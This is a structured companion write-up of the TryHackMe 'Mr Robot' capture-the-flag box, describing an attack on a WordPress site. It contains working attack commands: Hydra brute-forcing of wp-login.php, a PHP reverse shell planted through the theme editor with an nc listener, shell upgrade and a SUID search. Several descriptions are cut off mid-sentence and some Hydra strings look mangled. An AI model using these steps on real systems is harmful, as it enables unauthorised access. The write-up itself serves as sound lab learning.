# Mr Robot CTF

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0BE0A44C2D360EBB`
> Repository: Aymwvn/CTF-Writeups
> Original path: web/thm_mr_robot_ctf/README.md
> Source: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/web/thm_mr_robot_ctf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** medium

## Description

robots.txt as an accidental recon leak — robots.txt tells search engine crawlers which paths *not* to index, but it says nothing about access control. Listing a path there doesn't hide or protect it — it just becomes a map of "things the site owner didn't want indexed," which is often exactly what an attacker wants to see first. Wordlist deduplication (sort | uniq -d + sort | uniq -u) — a large scraped/generated wordlist (like fsocity.dic, built from words on the show's dialogue/site) usually has heavy duplication. sort file | uniq -d prints only lines that appear *more than once* (each shown once); sort file | uniq -u prints only lines that appear *exactly once*. Appending both outputs toge

## Concept

Reproduce the documented solution for Mr Robot CTF and recover the flag.

## Objective

Reproduce the documented solution for Mr Robot CTF and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 10/10 snippets parsed; none executed.

## Indicators

- Nmap enumeration · Web directory brute-forcing (gobuster) · robots.txt-based recon · Wordlist processing (sort/uniq deduplication) · WordPress username enumeration via error-messag

## Tools

nmap, gobuster, dirb, wget, netcat, python, file, hydra

## Phases

### recon: 1. Reconnaissance — Port Scan

Results: OS fingerprinting came back inconclusive (a spread of guesses from embedded-device Linux builds to modern kernels) — not unusual for a box behind TryHackMe's network layer. Note on the port 80/443 "closed" result: despite this scan, the web app was reachable and enumerated normally in every following step. The target's IP address changes partway through this writeup ({target_ip} → {target_ip}) between the earlier web-enum screenshots and the later exploitation screenshots — consiste

```bash
nmap -sV -O {target_ip}
```

### exploitation: 2. Web Enumeration — Directory Brute-Force

Key finds among the results: wp-login.php, wp-admin/, wp-content/, wp-includes/ — confirms this is a WordPress site admin (redirects toward /wp-admin/) license, readme — standard WP files, but worth checking for version disclosure robots.txt — flagged as 200, worth reading directly (see next step) Why: confirming the CMS immediately narrows the attack surface to "how do I get valid WordPress credentials" — WordPress's own attack surface (plugins, themes, wp-login.php, XML-RPC) is well-documented

```bash
gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirb/common.txt
```

### analysis: 3. Reading `robots.txt` — Finding the Wordlist and Key 1

Contents: Two files openly listed — robots.txt was only meant to keep search engines from *indexing* them, not stop a human from just requesting them directly. Visited key-1-of-3.txt directly: Key 1: 073403c8a58a1f8c — the remainder of the string was obscured by a browser text-selection highlight in the screenshot and wasn't fully captured; only the first 16 characters are confirmed here.

**Expected:** http://{target_ip}/robots.txt
...
User-agent: *
fsocity.dic
key-1-of-3.txt

### analysis: 4. Building a Targeted Wordlist from `fsocity.dic`

Before attacking the login, checked what the login page itself looks like: Standard wp-login.php — nothing unusual, so the plan became: get real credentials via fsocity.dic rather than trying to break the login mechanism itself. Sampled the raw wordlist: It's a large, messy list of words scraped from the show/site — plenty of duplicates. Downloaded it and deduplicated: Why: fsocity.dic downloaded as a 6.9MB file — full of repeated entries. Running it through Hydra unmodified would waste enormous

```bash
wget http://{target_ip}/fsocity.dic
sort fsocity.dic | uniq -d > fs-list
sort fsocity.dic | uniq -u >> fs-list
```

**Expected:** show/site — plenty of duplicates.

### enumeration: 5. Username Enumeration via Differential Error Messages

What this actually does: the *password* is fixed to fsociety and the wordlist is fed in as candidate usernames. The failure condition being tested is specifically "Invalid username" — WordPress's message when the username itself doesn't exist. Any attempt that *doesn't* trigger that string means the username is valid (even though the password is still wrong). Result: elliot (along with case variants Elliot / ELLIOT, since WordPress usernames are matched case-insensitively) came back as a valid u

```bash
hydra -L fs-list -p fsociety {target_ip} http-post-form \
  "/wp-login.php:log=^USER^&pwd= " -t 30
```

### exploitation: 6. Password Brute-Force

With a confirmed username, switched the same wordlist to attack the password field instead, using WordPress's actual wrong-password message as the new failure condition: Result: valid credentials found — elliot : ER28-0652.

```bash
hydra -l elliot -P fs-list {target_ip} http-post-form \
  "/wp-login.php:log=^USER^&pwd=  you entered for the username" -t 30
```

### analysis: 7. Gaining Code Execution — WordPress Theme Editor

Logged into /wp-admin as elliot. Referenced the pentestmonkey php-reverse-shell project as the payload source: Navigated to Appearance → Editor and pasted the reverse shell code into the active theme (twentyfifteen), editing only the two required lines: The editor confirmed "File edited successfully." — since Theme Editor writes are plain filesystem writes to files the webserver directly executes as PHP, this is code execution as soon as the corresponding file is requested. Note: the exact reque

```php
$ip = '{target_ip}';  // CHANGE THIS
$port = 4444;             // CHANGE THIS
```

### exploitation: 8. Catching the Shell

Landed a shell as the web server's low-privileged user (daemon), with the classic raw-pipe limitations (no TTY, no job control) that come with a first-stage nc catch.

```bash
nc -lvnp 1234
```

**Expected:** connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 51588
/bin/sh: 0: can't access tty; job control turned off
$

### analysis: 9. Finding the Password Hash for `robot`

Findings: key-2-of-3.txt — permissions -r--------, owned by robot:robot → Permission denied as daemon password.raw-md5 — world-readable, contains: robot: Why: the key file is deliberately locked down to the robot user only — the readable hash file right next to it is the intended path to actually *become* that user.

```bash
cd /home/robot
ls -la
cat key-2-of-3.txt
cat password.raw-md5
```

### exploitation: 11. Upgrading the Shell and Switching User

The pty.spawn call turns the raw nc pipe into a proper interactive Bash session (this step is what actually makes su's password prompt usable in the first place), and the cracked password logs in as robot. Attempted to read the second key: Key 2: Not captured — the command was issued but the flag value wasn't visible in the screenshot before it cut off.

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
su robot
Password:
```

### exploitation: 11. Upgrading the Shell and Switching User (command 2)

The pty.spawn call turns the raw nc pipe into a proper interactive Bash session (this step is what actually makes su's password prompt usable in the first place), and the cracked password logs in as robot. Attempted to read the second key: Key 2: Not captured — the command was issued but the flag value wasn't visible in the screenshot before it cut off.

```bash
cat /home/robot/key-2-of-3.txt
```

### privilege_escalation: 12. Privilege Escalation — Finding a SUID `nmap`

Most of the results are expected system binaries (passwd, sudo, su, pkexec, etc.) — but one stands out: /usr/local/bin/nmap. A non-default install location for nmap, carrying the SUID bit, is not normal on a stock system and is a strong signal this was deliberately placed as the intended escalation path.

```bash
find / -perm -u=s -type f 2>/dev/null
```

## Lessons Learned

- robots.txt is a hint list for attackers, not an access control mechanism.
- The single biggest turning point in this box — finding fsocity.dic and key-1-of-3.txt — came from reading a file whose entire purpose is "please don't index this," which says nothing about whether a human with a browser can request it directly.
- Differential error messages are a real, exploitable vulnerability class, not just an academic OWASP bullet point.
- Splitting the Hydra attack into "enumerate the username using the *username* failure message" and then "crack the password using the *password* failure message" is a clean, repeatable two-stage technique worth remembering as a pattern, not just a one-off trick for this box.
- A wordlist is only as useful as its signal-to-noise ratio.
- fsocity.dic at 6.9MB with heavy duplication would have made the brute-force painfully slow; the sort | uniq -d + sort | uniq

## Source

- Repository: `Aymwvn/CTF-Writeups`
- Path: `web/thm_mr_robot_ctf/README.md`
- Commit: `ab5c7caad986ebdfcc99c1677aea89f82f12d053`
- URL: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/web/thm_mr_robot_ctf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
